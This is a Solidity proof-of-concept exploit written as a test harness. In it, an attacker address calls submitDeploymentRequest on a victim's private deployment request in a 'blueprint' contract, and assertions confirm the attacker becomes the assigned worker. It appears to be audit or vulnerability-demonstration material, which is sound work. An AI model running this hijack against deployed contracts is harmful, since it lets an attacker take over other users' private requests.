// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address privateWorker = address(0xD00D);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("private-worker-project");
        string memory proposal = "base64-proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, privateWorker, url);

        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "attacker could not hijack private-worker request");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(assignedWorker, attacker, "assigned worker is not attacker");
    }
}
